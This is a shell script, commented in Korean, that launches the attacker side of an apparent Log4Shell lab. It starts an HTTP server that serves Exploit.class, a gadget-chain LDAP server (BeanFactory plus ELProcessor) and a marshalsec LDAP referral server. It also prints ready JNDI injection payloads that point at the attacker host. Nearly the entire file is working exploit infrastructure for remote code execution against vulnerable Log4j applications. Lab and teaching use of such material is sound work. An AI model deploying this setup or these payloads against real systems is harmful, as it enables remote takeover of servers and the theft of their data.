#!/bin/sh
# ============================================================
# attacker 엔트리포인트 (두 가지 LDAP 서버 + HTTP 서버)
#
#  1) HTTP 서버(:8888)       → Exploit.class 제공 (원격 클래스 로딩용)
#  2) marshalsec LDAP(:1389) → JNDI Reference (remote codebase)
#  3) Gadget LDAP(:1390)     → BeanFactory+ELProcessor (로컬 가젯 체인)
# ============================================================
set -e
cd /attacker

echo "============================================================"
echo " Log4Shell Lab - Attacker Container"
echo "============================================================"

# --- 1) HTTP class server (Exploit.class 제공) ---
echo "[*] HTTP class server  : http://0.0.0.0:8888/  (Exploit.class)"
python3 -m http.server 8888 >/attacker/http.log 2>&1 &

# --- 2) Gadget Chain LDAP server (로컬 가젯 체인) ---
echo "[*] Gadget LDAP server : ldap://0.0.0.0:1390/"
echo "[*]   -> BeanFactory + ELProcessor (Nashorn)"
echo "[*]   -> trustURLCodebase 무관!"
java -cp .:/attacker/marshalsec.jar:/attacker/tomcat-embed-core-9.0.46.jar GadgetLDAPServer 1390 \
    >/attacker/gadget-ldap.log 2>&1 &

# 짧은 대기 (Gadget LDAP 서버 준비)
sleep 2

# --- 3) marshalsec LDAP referral server (원격 클래스 로딩) ---
echo "[*] marshalsec LDAP    : ldap://0.0.0.0:1389/Exploit"
echo "[*]   -> referral to   : http://attacker:8888/#Exploit"
echo "[*]"
echo "[*] 공격 페이로드 (원격 클래스 로딩):"
echo "[*]   \${jndi:ldap://attacker:1389/Exploit}"
echo "[*]"
echo "[*] 공격 페이로드 (로컬 가젯 체인):"
echo "[*]   \${jndi:ldap://attacker:1390/Exploit}"
echo "[*] =========================================================="

exec java -cp marshalsec.jar \
    marshalsec.jndi.LDAPRefServer "http://attacker:8888/#Exploit"
